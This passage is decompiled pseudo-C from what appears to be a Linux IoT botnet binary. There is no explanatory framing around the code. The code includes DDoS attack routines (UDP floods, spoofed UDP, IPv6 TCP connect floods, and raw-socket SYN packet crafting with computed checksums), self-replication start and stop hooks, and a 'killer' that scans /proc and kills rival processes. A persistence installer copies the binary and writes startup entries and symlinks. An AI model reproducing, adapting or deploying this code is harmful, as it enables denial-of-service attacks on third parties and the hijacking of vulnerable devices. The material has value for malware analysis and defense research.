          uVar25 = *param_1;
          uVar5 = *(undefined4 *)(iVar10 + 0x14a74);
          uVar11 = *(undefined4 *)(iVar10 + 0x14a78);
          uVar19 = *(undefined4 *)(iVar10 + 0x14a7c);
          uStack_a0 = *(undefined4 *)(iVar10 + 0x14a80);
          local_ac = (byte)uVar5;
          bStack_ab = (byte)((uint)uVar5 >> 8);
          uStack_aa = (undefined2)((uint)uVar5 >> 0x10);
          local_a8 = (undefined1)uVar11;
          uStack_a7 = (undefined1)((uint)uVar11 >> 8);
          uStack_a6 = (undefined1)((uint)uVar11 >> 0x10);
          uStack_a5 = (undefined1)((uint)uVar11 >> 0x18);
          uStack_a4 = (undefined1)uVar19;
          uStack_a3 = (undefined1)((uint)uVar19 >> 8);
          uStack_a2 = (undefined2)((uint)uVar19 >> 0x10);
          bStack_9c = (byte)*(undefined4 *)(iVar10 + 0x14a84);
          uVar6 = now_ms();
          pbVar26 = &bStack_9c;
          uVar18 = 0x38;
          do {
            uVar23 = 0x20 - uVar18;
            uVar22 = uVar18 - 0x20;
            uVar15 = uVar18 & 0xff;
            uVar18 = uVar18 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)((uVar6 ^ uVar25) >> uVar15) | (byte)(0 << (uVar23 & 0xff)) |
                       (byte)(0 >> (uVar22 & 0xff));
          } while (uVar18 != 0xfffffff8);
          sVar13 = 0x22;
          abStack_93[0] = 4;
          abStack_93[1] = 0x60;
        }
        else {
          local_ac = 0x1c;
          uVar6 = now_ms();
          uVar18 = 0x38;
          pbVar26 = &local_ac;
          do {
            uVar22 = 0x20 - uVar18;
            uVar15 = uVar18 - 0x20;
            uVar25 = uVar18 & 0xff;
            uVar18 = uVar18 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)(uVar6 >> uVar25) | (byte)(0 << (uVar22 & 0xff)) |
                       (byte)(0 >> (uVar15 & 0xff));
          } while (uVar18 != 0xfffffff8);
          sVar13 = 0x29;
          uVar5 = *(undefined4 *)(iVar9 + 0x14a2c);
          uVar11 = *(undefined4 *)(iVar9 + 0x14a34);
          uVar19 = *(undefined4 *)(iVar9 + 0x14a38);
          uStack_a3 = (undefined1)uVar5;
          uStack_a2 = (undefined2)((uint)uVar5 >> 8);
          uStack_a0._1_3_ = (undefined3)*(undefined4 *)(iVar9 + 0x14a30);
          uStack_a0 = CONCAT31(uStack_a0._1_3_,(char)((uint)uVar5 >> 0x18));
          bStack_9c = (byte)((uint)*(undefined4 *)(iVar9 + 0x14a30) >> 0x18);
          bStack_9b = (byte)uVar11;
          uStack_9a = (ushort)((uint)uVar11 >> 8);
          uStack_98 = (undefined1)((uint)uVar11 >> 0x18);
          uStack_97 = (undefined1)uVar19;
          local_96 = (ushort)((uint)uVar19 >> 8);
          bStack_94 = (byte)((uint)uVar19 >> 0x18);
          rand_str(abStack_93,0x10);
        }
        sendto(iVar8,&local_ac,sVar13,0,&local_c8,0x10);
        uVar6 = uVar21;
        if ((uVar21 & 7) == 0) {
          uVar21 = rand_next();
          uVar21 = uVar21 % 200 - 0x2e78;
          local_c8.sa_data._0_2_ = (ushort)((uVar21 & 0xff) << 8) | (ushort)(uVar21 >> 8) & 0xff;
          sendto(iVar8,&local_ac,sVar13,0,&local_c8,0x10);
          local_c8.sa_data._0_2_ = uVar2;
        }
      }
      goto LAB_00014e40;
    }
    goto LAB_00014fdc;
  case '\x19':
    if (**(int **)(DAT_00014fb8 + 0x14bee + DAT_00014f6c) == local_2c) {
      uVar5 = atk_cod();
      return uVar5;
    }
    break;
  case '\x1b':
    uVar6 = (uint)(byte)param_1[0x202];
    if ((char)param_1[3] == '\0') {
      uVar17 = 0;
      if (uVar6 == 0) goto LAB_00014fdc;
LAB_00014ad8:
      uVar21 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\0') {
          if (1 < param_1[uVar21 * 0x82 + 0x284]) {
            uVar2 = *(ushort *)((int)param_1 + uVar21 * 0x208 + 0x80d);
            uVar6 = 0x75a8;
            if (uVar2 != 0) {
              uVar6 = (uVar2 & 0xff) << 8 | (uint)(uVar2 >> 8);
            }
            goto LAB_00014b16;
          }
          break;
        }
        uVar21 = uVar21 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar21 != uVar6);
    }
    else {
      uVar17 = param_1[4];
      if (uVar6 != 0) goto LAB_00014ad8;
    }
    uVar6 = 0x50;
LAB_00014b16:
    if ((uVar17 == 0) || (iVar8 = socket(2,2,0x11), iVar8 < 0)) goto LAB_00014fdc;
    local_c8.sa_data._0_2_ = (ushort)((uVar6 & 0xff) << 8) | (ushort)(uVar6 >> 8);
    local_c8.sa_data._4_2_ = (ushort)((uVar17 << 0x18) >> 0x10) | (ushort)(uVar17 >> 8) & 0xff;
    local_c8.sa_data._2_2_ = (ushort)((uVar17 >> 0x10 & 0xff) << 8) | (ushort)(byte)(uVar17 >> 0x18)
    ;
    local_c8.sa_data[6] = '\0';
    local_c8.sa_data[7] = '\0';
    local_c8.sa_data[8] = '\0';
    local_c8.sa_data[9] = '\0';
    local_c8.sa_data[10] = '\0';
    local_c8.sa_data[0xb] = '\0';
    local_c8.sa_data[0xc] = '\0';
    local_c8.sa_data[0xd] = '\0';
    local_c8.sa_family = 2;
    iVar10 = now_ms();
    iVar9 = DAT_00014fac;
    uVar6 = param_1[2];
    while (uVar17 = now_ms(), uVar17 < uVar6 * 1000 + iVar10) {
      uVar17 = rand_next();
      __s = *(char **)(iVar9 + (uVar17 - (((uint)((ulonglong)uVar17 * 0xaaaaaaab >> 0x20) &
                                          0xfffffffe) + uVar17 / 3)) * 4 + 0x14b8a);
      sVar13 = strlen(__s);
      sendto(iVar8,__s,sVar13,0,&local_c8,0x10);
    }
    uVar5 = 0;
    close(iVar8);
    goto LAB_000147a8;
  case '\x1d':
    qv3_selfrep_run();
    goto LAB_00014c08;
  case '\x1e':
    qv3_selfrep_stop();
LAB_00014c08:
    uVar5 = 0;
    goto LAB_000147a8;
  case '\x1f':
    if (**(int **)(DAT_00014f94 + 0x148da + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udpv6();
      return uVar5;
    }
    break;
  case ' ':
    uVar6 = 0;
    puVar14 = param_1;
    if ((byte)param_1[0x202] != 0) {
      do {
        if ((char)puVar14[0x203] == '\0') {
          if (1 < param_1[uVar6 * 0x82 + 0x284]) {
            uVar2 = *(ushort *)((int)param_1 + uVar6 * 0x208 + 0x80d);
            if (uVar2 != 0) {
              uVar6 = (uVar2 & 0xff) << 8 | (uint)(uVar2 >> 8);
              goto LAB_00014808;
            }
          }
          break;
        }
        uVar6 = uVar6 + 1;
        puVar14 = puVar14 + 0x82;
      } while ((byte)param_1[0x202] != uVar6);
    }
    uVar6 = 0x50;
LAB_00014808:
    _Var7 = prop_int(param_1,9,0);
    iVar8 = prop_int(param_1,10,0x20);
    iVar9 = prop_host_v6_constprop_0(param_1,&local_ac);
    if (iVar9 == 0) {
      local_c8.sa_data[2] = '\0';
      local_c8.sa_data[3] = '\0';
      local_c8.sa_data[4] = '\0';
      local_c8.sa_data[5] = '\0';
      if (0x3f < iVar8) {
        iVar8 = 0x40;
      }
      local_c8.sa_data._0_2_ = (ushort)((uVar6 & 0xff) << 8) | (ushort)(uVar6 >> 8);
      if (iVar8 < 1) {
        iVar8 = 1;
      }
      local_c8.sa_family = 10;
      local_c8.sa_data._6_2_ = local_c8.sa_data._2_2_;
      local_c8.sa_data._8_2_ = local_c8.sa_data._4_2_;
      local_c8.sa_data._10_2_ = local_c8.sa_data._2_2_;
      local_c8.sa_data._12_2_ = local_c8.sa_data._4_2_;
      iStack_b8 = iVar9;
      local_b4 = iVar9;
      iStack_b0 = iVar9;
      iVar9 = inet_pton(10,(char *)&local_ac,local_c8.sa_data + 6);
      if (iVar9 == 1) {
        iVar9 = now_ms();
        uVar6 = param_1[2];
        while( true ) {
          uVar17 = now_ms();
          uVar5 = 0;
          if (uVar6 * 1000 + iVar9 <= uVar17) break;
          iVar10 = 0;
          do {
            iVar12 = socket(10,1,0);
            if (-1 < iVar12) {
              uVar17 = fcntl64(iVar12,3,0);
              if (-1 < (int)uVar17) {
                fcntl64(iVar12,4,uVar17 | 0x800);
              }
              connect(iVar12,&local_c8,0x1c);
              close(iVar12);
            }
            iVar10 = iVar10 + 1;
          } while (iVar8 != iVar10);
          __useconds = _Var7;
          if ((int)_Var7 < 1) {
            __useconds = 2000;
          }
          usleep(__useconds);
        }
        goto LAB_000147a8;
      }
    }
    goto LAB_00014fdc;
  case '!':
    if (**(int **)(DAT_00014f8c + 0x14758 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udp_spoof();
      return uVar5;
    }
    break;
  case '#':
    uVar6 = (uint)(byte)param_1[0x202];
    local_d4 = 1;
    if ((char)param_1[3] == '\0') {
      if (uVar6 == 0) goto LAB_00014fdc;
      local_f0 = 0;
LAB_00014566:
      uVar17 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\0') {
          if ((1 < param_1[uVar17 * 0x82 + 0x284]) &&
             (uVar2 = *(ushort *)((int)param_1 + uVar17 * 0x208 + 0x80d), uVar2 != 0)) {
            local_e8 = uVar2 << 8 | uVar2 >> 8;
            goto LAB_000145a2;
          }
          break;
        }
        uVar17 = uVar17 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar6 != uVar17);
      local_e8 = 0x50;
LAB_000145a2:
      uVar17 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\r') {
          if (param_1[uVar17 * 0x82 + 0x284] != 0) {
            uVar1 = *(undefined1 *)((int)param_1 + uVar17 * 0x208 + 0x80d);
            goto LAB_000145d6;
          }
          break;
        }
        uVar17 = uVar17 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar6 != uVar17);
      uVar1 = 0x40;
    }
    else {
      local_f0 = param_1[4];
      if (uVar6 != 0) goto LAB_00014566;
      local_e8 = 0x50;
      uVar1 = 0x40;
    }
LAB_000145d6:
    _Var7 = prop_int(param_1,9,0);
    if ((local_f0 != 0) && (iVar8 = socket(2,3,6), -1 < iVar8)) {
      iVar9 = setsockopt(iVar8,0,3,&local_d4,4);
      if (iVar9 == 0) {
        iVar9 = now_ms();
        uVar6 = param_1[2];
        while (uVar17 = now_ms(), uVar17 < uVar6 * 1000 + iVar9) {
          uVar5 = rand_next();
          local_d0[2] = local_e8;
          local_d0[0] = 0x50;
          local_d0[1] = 0x1bb;
          uVar17 = rand_next();
          uVar2 = local_d0[uVar17 - (((uint)((ulonglong)uVar17 * 0xaaaaaaab >> 0x20) & 0xfffffffe) +
                                    uVar17 / 3)];
          memset(&local_ac,0,0x40);
          local_ac = 0x45;
          uVar17 = local_f0 << 0x18 | (local_f0 >> 8 & 0xff) << 0x10;
          uVar21 = uVar17 | (local_f0 >> 0x10 & 0xff) << 8 | local_f0 >> 0x18;
          uVar4 = rand_next();
          bStack_9c = (byte)(local_f0 >> 0x18);
          bStack_9b = (byte)(local_f0 >> 0x10);
          uStack_9a = (ushort)(uVar17 >> 0x10);
          uVar16 = uStack_9a;
          uStack_aa = 0x2800;
          local_a8 = (undefined1)((ushort)uVar4 >> 8);
          uStack_a7 = (undefined1)uVar4;
          uStack_a3 = 6;
          uStack_a4 = uVar1;
          uStack_a0 = uVar5;
          uVar17 = rand_next();
          local_96 = uVar2 << 8 | uVar2 >> 8;
          iVar10 = uVar17 % 0xfbff + 0x400;
          uStack_98 = (undefined1)((uint)iVar10 >> 8);
          uStack_97 = (undefined1)iVar10;
          uVar11 = rand_next();
          bStack_94 = (byte)uVar11;
          abStack_93[0] = (byte)((uint)uVar11 >> 8);
          abStack_93[1] = (byte)((uint)uVar11 >> 0x10);
          abStack_93[2] = (byte)((uint)uVar11 >> 0x18);
          abStack_93[3] = 0;
          abStack_93[4] = 0;
          abStack_93[5] = 0;
          abStack_93[6] = 0;
          abStack_93[7] = 0x50;
          abStack_93[8] = 2;
          abStack_93[9] = 0xff;
          abStack_93[10] = 0xff;
          local_88 = checksum_tcpudp(&uStack_98,0x14,uVar5,uVar21,6);
          uStack_a2 = checksum_generic(&local_ac,0x14);
          local_c8.sa_data[0] = '\0';
          local_c8.sa_data[1] = '\0';
          local_c8.sa_data[6] = '\0';
          local_c8.sa_data[7] = '\0';
          local_c8.sa_data[0xc] = '\0';
          local_c8.sa_data[0xd] = '\0';
          local_c8.sa_data._2_2_ = SUB42(uVar21,0);
          local_c8.sa_data[8] = '\0';
          local_c8.sa_data[9] = '\0';
          local_c8.sa_data[10] = '\0';
          local_c8.sa_data[0xb] = '\0';
          local_c8.sa_family = 2;
          local_c8.sa_data._4_2_ = uVar16;
          sendto(iVar8,&local_ac,0x28,0,&local_c8,0x10);
          if (0 < (int)_Var7) {
            usleep(_Var7);
          }
        }
        close(iVar8);
        uVar5 = 0;
        goto LAB_000147a8;
      }
      close(iVar8);
    }
LAB_00014fdc:
    uVar5 = 0xffffffff;
LAB_000147a8:
    if (**(int **)(DAT_00014f90 + 0x147b4 + DAT_00014f6c) == local_2c) {
      return uVar5;
    }
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_killer_once @ 000157d0
// ---------------------------------------------------------

int qv3_killer_once(void)

{
  byte bVar1;
  DIR *__dirp;
  dirent64 *pdVar2;
  ushort **ppuVar3;
  long __pid;
  __pid_t _Var4;
  int iVar5;
  size_t sVar6;
  __int32_t **pp_Var7;
  DIR *__dirp_00;
  long __pid_00;
  FILE *__stream;
  char *pcVar8;
  byte *pbVar9;
  long lVar10;
  __int32_t *p_Var11;
  int iVar12;
  int *piVar13;
  __pid_t *p_Var14;
  uint uVar15;
  char *pcVar16;
  byte *__nptr;
  int *piVar17;
  undefined4 *puVar18;
  bool bVar19;
  int local_404;
  char acStack_3ec [64];
  char acStack_3ac [128];
  undefined1 auStack_32c [256];
  byte local_22c [512];
  int local_2c;
  
  p_Var14 = (__pid_t *)(DAT_00015d24 + 0x157ea);
  local_2c = **(int **)(DAT_00015d1c + 0x157e0 + DAT_00015d20);
  if (*p_Var14 == 0) {
    _Var4 = getpid();
    *p_Var14 = _Var4;
  }
  __dirp = opendir((char *)(DAT_00015d28 + 0x15802));
  if (__dirp == (DIR *)0x0) {
    local_404 = 0;
  }
  else {
    local_404 = 0;
    piVar17 = (int *)(DAT_00015d2c + 0x15818);
LAB_00015816:
    pdVar2 = readdir64(__dirp);
    if (pdVar2 != (dirent64 *)0x0) {
      while (uVar15 = (uint)(byte)pdVar2->d_name[0], uVar15 != 0) {
        pcVar8 = pdVar2->d_name;
        ppuVar3 = __ctype_b_loc();
        pcVar16 = pcVar8;
        do {
          if (-1 < (int)((uint)(*ppuVar3)[uVar15] << 0x14)) goto LAB_00015816;
          pcVar16 = pcVar16 + 1;
          bVar1 = *pcVar16;
          uVar15 = (uint)bVar1;
        } while (uVar15 != 0);
        __pid = strtol(pcVar8,(char **)0x0,10);
        iVar12 = *piVar17;
        bVar19 = SBORROW4(iVar12,__pid);
        iVar5 = iVar12 - __pid;
        if (iVar12 != __pid) {
          bVar19 = SBORROW4(__pid,1);
          iVar5 = __pid + -1;
        }
        if (((iVar12 == __pid || __pid == 1) || iVar5 < 0 != bVar19) ||
           (_Var4 = getppid(), _Var4 == __pid)) break;
        __snprintf_chk(auStack_32c,0x100,2,0x100,DAT_00015d30 + 0x15876,pcVar8);
        iVar5 = read_first_line(auStack_32c,acStack_3ac,0x80);
        if (iVar5 < 0) break;
        sVar6 = strlen(acStack_3ac);
        if (0x3e < sVar6) {
          sVar6 = 0x3f;
        }
        memcpy_ifunc(local_22c,acStack_3ac,sVar6);
        local_22c[sVar6] = bVar1;
        uVar15 = (uint)local_22c[0];
        if (uVar15 != 0) {
          pp_Var7 = __ctype_tolower_loc();
          p_Var11 = *pp_Var7;
          pbVar9 = local_22c;
          do {
            *pbVar9 = (byte)p_Var11[uVar15];
            pbVar9 = pbVar9 + 1;
            uVar15 = (uint)*pbVar9;
          } while (uVar15 != 0);
        }
        sVar6 = 7;
        puVar18 = (undefined4 *)(DAT_00015d34 + 0x158da);
        pcVar16 = (char *)(DAT_00015d38 + 0x158dc);
        while (iVar5 = strncmp((char *)local_22c,pcVar16,sVar6), iVar5 != 0) {
          puVar18 = puVar18 + 1;
          pcVar16 = (char *)*puVar18;
          if (pcVar16 == (char *)0x0) {
            __snprintf_chk(auStack_32c,0x100,2,0x100,DAT_00015d58 + 0x15a20,pcVar8);
            iVar5 = read_first_line(auStack_32c,local_22c,0x200);
            if ((iVar5 < 0) ||
               ((((((((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d5c + 0x15a44)),
                      pcVar16 == (char *)0x0 &&
                      (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d60 + 0x15a54)),
                      pcVar16 == (char *)0x0)) &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d64 + 0x15a64)),
                     pcVar16 == (char *)0x0)) &&
                    ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d68 + 0x15a74)),
                     pcVar16 == (char *)0x0 &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d6c + 0x15a84)),
                     pcVar16 == (char *)0x0)))) &&
                   ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d70 + 0x15a94)),
                    pcVar16 == (char *)0x0 &&
                    ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d74 + 0x15aa4)),
                     pcVar16 == (char *)0x0 &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d78 + 0x15ab4)),
                     pcVar16 == (char *)0x0)))))) &&
                  (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d7c + 0x15ac4)),
                  pcVar16 == (char *)0x0)) &&
                 ((((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d80 + 0x15ad4)),
                    pcVar16 == (char *)0x0 &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d84 + 0x15ae4)),
                    pcVar16 == (char *)0x0)) &&
                   (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d88 + 0x15af4)),
                   pcVar16 == (char *)0x0)) &&
                  (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d8c + 0x15b04)),
                    pcVar16 == (char *)0x0 &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d90 + 0x15b14)),
                    pcVar16 == (char *)0x0)) &&
                   ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d94 + 0x15b24)),
                    pcVar16 == (char *)0x0 &&
                    ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d98 + 0x15b34)),
                     pcVar16 == (char *)0x0 &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015d9c + 0x15b44)),
                     pcVar16 == (char *)0x0)))))))))) &&
                ((((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015da0 + 0x15b54)),
                   pcVar16 == (char *)0x0 &&
                   (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015da4 + 0x15b64)),
                     pcVar16 == (char *)0x0 &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015da8 + 0x15b74)),
                     pcVar16 == (char *)0x0)) &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dac + 0x15b84)),
                    pcVar16 == (char *)0x0)))) &&
                  (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015db0 + 0x15b94)),
                    pcVar16 == (char *)0x0 &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015db4 + 0x15ba4)),
                    pcVar16 == (char *)0x0)) &&
                   (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015db8 + 0x15bb4)),
                     pcVar16 == (char *)0x0 &&
                     ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dbc + 0x15bc4)),
                      pcVar16 == (char *)0x0 &&
                      (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dc0 + 0x15bd4)),
                      pcVar16 == (char *)0x0)))) &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dc4 + 0x15be4)),
                    pcVar16 == (char *)0x0)))))) &&
                 (((((((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dc8 + 0x15bf4)),
                       pcVar16 == (char *)0x0 &&
                       (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dcc + 0x15c04)),
                       pcVar16 == (char *)0x0)) &&
                      (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dd0 + 0x15c14)),
                      pcVar16 == (char *)0x0)) &&
                     ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dd4 + 0x15c24)),
                      pcVar16 == (char *)0x0 &&
                      (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dd8 + 0x15c34)),
                      pcVar16 == (char *)0x0)))) &&
                    (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015ddc + 0x15c44)),
                    pcVar16 == (char *)0x0)) &&
                   (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015de0 + 0x15c54)),
                     pcVar16 == (char *)0x0 &&
                     (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015de4 + 0x15c64)),
                     pcVar16 == (char *)0x0)) &&
                    ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015de8 + 0x15c74)),
                     pcVar16 == (char *)0x0 &&
                     (((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dec + 0x15c84)),
                       pcVar16 == (char *)0x0 &&
                       (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015df0 + 0x15c94)),
                       pcVar16 == (char *)0x0)) &&
                      (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015df4 + 0x15ca4)),
                      pcVar16 == (char *)0x0)))))))) &&
                  ((pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015df8 + 0x15cb4)),
                   pcVar16 == (char *)0x0 &&
                   (pcVar16 = strstr((char *)local_22c,(char *)(DAT_00015dfc + 0x15cc4)),
                   pcVar16 == (char *)0x0)))))))))) goto LAB_00015816;
            break;
          }
          sVar6 = strlen(pcVar16);
        }
        __dirp_00 = opendir((char *)(DAT_00015d3c + 0x15902));
        if (__dirp_00 != (DIR *)0x0) {
          piVar13 = (int *)(DAT_00015d40 + 0x15912);
          iVar5 = DAT_00015d44 + 0x1591a;
          pcVar16 = (char *)(DAT_00015d48 + 0x15922);
LAB_00015922:
          pdVar2 = readdir64(__dirp_00);
          if (pdVar2 != (dirent64 *)0x0) {
            while (uVar15 = (uint)(byte)pdVar2->d_name[0], uVar15 != 0) {
              pcVar8 = pdVar2->d_name;
              do {
                if (-1 < (int)((uint)(*ppuVar3)[uVar15] << 0x14)) goto LAB_00015922;
                pcVar8 = pcVar8 + 1;
                uVar15 = (uint)(byte)*pcVar8;
              } while (uVar15 != 0);
              __pid_00 = strtol(pdVar2->d_name,(char **)0x0,10);
              if (__pid_00 == *piVar13) break;
              bVar19 = SBORROW4(__pid,__pid_00);
              iVar12 = __pid - __pid_00;
              if (__pid != __pid_00) {
                bVar19 = SBORROW4(__pid_00,1);
                iVar12 = __pid_00 + -1;
              }
              if ((__pid == __pid_00 || __pid_00 == 1) || iVar12 < 0 != bVar19) break;
              __snprintf_chk(acStack_3ec,0x40,2,0x40,iVar5,__pid_00);
              __stream = fopen64(acStack_3ec,pcVar16);
              if (__stream == (FILE *)0x0) break;
              pcVar8 = fgets((char *)local_22c,0x100,__stream);
              if (pcVar8 != (char *)0x0) {
                pbVar9 = local_22c;
                __nptr = (byte *)0x0;
                for (iVar12 = 0; pcVar8 = strchr((char *)pbVar9,0x20),
                    pcVar8 != (char *)0x0 && iVar12 != 3; iVar12 = iVar12 + 1) {
                  pbVar9 = (byte *)(pcVar8 + 1);
                  __nptr = pbVar9;
                }
                if ((__nptr != (byte *)0x0) &&
                   (lVar10 = strtol((char *)__nptr,(char **)0x0,10), __pid == lVar10)) {
                  kill(__pid_00,9);
                }
              }
              fclose(__stream);
              pdVar2 = readdir64(__dirp_00);
              if (pdVar2 == (dirent64 *)0x0) goto LAB_000159ac;
            }
            goto LAB_00015922;
          }
LAB_000159ac:
          closedir(__dirp_00);
        }
        kill(__pid,9);
        local_404 = local_404 + 1;
        pdVar2 = readdir64(__dirp);
        if (pdVar2 == (dirent64 *)0x0) goto LAB_000159cc;
      }
      goto LAB_00015816;
    }
LAB_000159cc:
    iVar5 = DAT_00015d4c;
    closedir(__dirp);
    pcVar16 = (char *)(DAT_00015d50 + 0x159dc);
    puVar18 = (undefined4 *)(iVar5 + 0x15c7e);
    do {
      unlink(pcVar16);
      puVar18 = puVar18 + 1;
      pcVar16 = (char *)*puVar18;
    } while (pcVar16 != (char *)0x0);
  }
  if (**(int **)(DAT_00015d54 + 0x159f2 + DAT_00015d20) != local_2c) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return local_404;
}


// ---------------------------------------------------------
// Function: qv3_killer_thread @ 00015e00
// ---------------------------------------------------------

void qv3_killer_thread(int *param_1)

{
  int iVar1;
  
  iVar1 = 0x1e;
  if (param_1 != (int *)0x0) {
    iVar1 = *param_1;
  }
  do {
    qv3_killer_once();
    sleep_ms(iVar1 * 1000);
  } while( true );
}


// ---------------------------------------------------------
// Function: qv3_killer_protect @ 00015e1c
// ---------------------------------------------------------

void qv3_killer_protect(void)

{
  FILE *__s;
  
  __s = fopen64((char *)(DAT_00015e4c + 0x15e28),(char *)(DAT_00015e48 + 0x15e26));
  if (__s != (FILE *)0x0) {
    fwrite((void *)(DAT_00015e50 + 0x15e38),1,5,__s);
    fclose(__s);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: qv3_killer_run @ 00015e54
// ---------------------------------------------------------

void qv3_killer_run(void)

{
  undefined4 *__arg;
  __start_routine *__start_routine;
  pthread_t local_10;
  int local_c;
  
  local_c = **(int **)(DAT_00015ea8 + 0x15e5e + DAT_00015eac);
  __arg = (undefined4 *)malloc(4);
  if (__arg != (undefined4 *)0x0) {
    __start_routine = (__start_routine *)(DAT_00015eb0 + 0x15e7c);
    *__arg = 0xf;
    pthread_create(&local_10,(pthread_attr_t *)0x0,__start_routine,__arg);
    pthread_detach(local_10);
  }
  if (**(int **)(DAT_00015eb4 + 0x15e90 + DAT_00015eac) == local_c) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_persist_install @ 00015f90
// ---------------------------------------------------------

undefined4 qv3_persist_install(void)

{
  int iVar1;
  ssize_t sVar2;
  int iVar3;
  FILE *pFVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  char *pcVar9;
  undefined4 *puVar10;
  undefined4 local_15c;
  undefined4 uStack_158;
  undefined4 uStack_154;
  undefined2 uStack_150;
  undefined1 local_14e;
  char acStack_11c [256];
  int local_1c;
  
  local_1c = **(int **)(DAT_0001610c + 0x15fa0 + DAT_00016110);
  sVar2 = readlink((char *)(DAT_00016114 + 0x15fa6),acStack_11c,0xff);
  iVar3 = DAT_0001611c;
  if (sVar2 < 1) {
    uVar6 = 0xffffffff;
  }
  else {
    acStack_11c[sVar2] = '\0';
    puVar10 = (undefined4 *)(DAT_0001611c + 0x15fce);
    uVar6 = *(undefined4 *)(DAT_00016118 + 0x15fce);
    uVar5 = *(undefined4 *)(DAT_00016118 + 0x15fd2);
    pcVar9 = (char *)(DAT_00016120 + 0x15fd6);
    *puVar10 = *(undefined4 *)(DAT_00016118 + 0x15fca);
    *(undefined4 *)(iVar3 + 0x15fd2) = uVar6;
    *(short *)(iVar3 + 0x15fd6) = (short)uVar5;
    *(char *)(iVar3 + 0x15fd8) = (char)((uint)uVar5 >> 0x10);
    copy_file(acStack_11c,puVar10);
    copy_file(acStack_11c,DAT_00016124 + 0x15fee);
    copy_file(acStack_11c,DAT_00016128 + 0x15ff8);
    iVar3 = access(pcVar9,2);
    if ((iVar3 == 0) &&
       (pFVar4 = fopen64(pcVar9,(char *)(DAT_0001612c + 0x16010)), pFVar4 != (FILE *)0x0)) {
      ___fprintf_chk(pFVar4,2,DAT_00016130 + 0x16022,puVar10);
      fclose(pFVar4);
      uVar6 = 0;
    }
    else {
      uVar6 = 0xffffffff;
    }
    iVar3 = open64((char *)(DAT_00016134 + 0x16038),0x241,0x1a4);
    if (-1 < iVar3) {
      sVar2 = write(iVar3,(void *)(DAT_00016138 + 0x16046),0x18);
      if (sVar2 == 0x18) {
        uVar6 = 0;
        close(iVar3);
      }
      else {
        close(iVar3);
      }
    }
    pcVar9 = (char *)(DAT_0001613c + 0x1605c);
    pFVar4 = fopen64(pcVar9,(char *)(DAT_00016140 + 0x1605e));
    iVar3 = DAT_0001614c;
    if (pFVar4 != (FILE *)0x0) {
      ___fprintf_chk(pFVar4,2,DAT_00016148 + 0x16078,DAT_00016144 + 0x16072);
      iVar1 = DAT_00016150;
      fclose(pFVar4);
      chmod(pcVar9,0x1ed);
      iVar7 = 2;
      do {
        iVar8 = iVar7 + 1;
        __snprintf_chk(acStack_11c,0x80,2,0x80,iVar3 + 0x16086,iVar7);
        local_15c = *(undefined4 *)(iVar1 + 0x1608a);
        uStack_158 = *(undefined4 *)(iVar1 + 0x1608e);
        uStack_154 = *(undefined4 *)(iVar1 + 0x16092);
        uStack_150 = (undefined2)*(undefined4 *)(iVar1 + 0x16096);
        local_14e = (undefined1)((uint)*(undefined4 *)(iVar1 + 0x16096) >> 0x10);
        unlink(acStack_11c);
        symlink((char *)&local_15c,acStack_11c);
        iVar7 = iVar8;
      } while (iVar8 != 6);
      uVar6 = 0;
    }
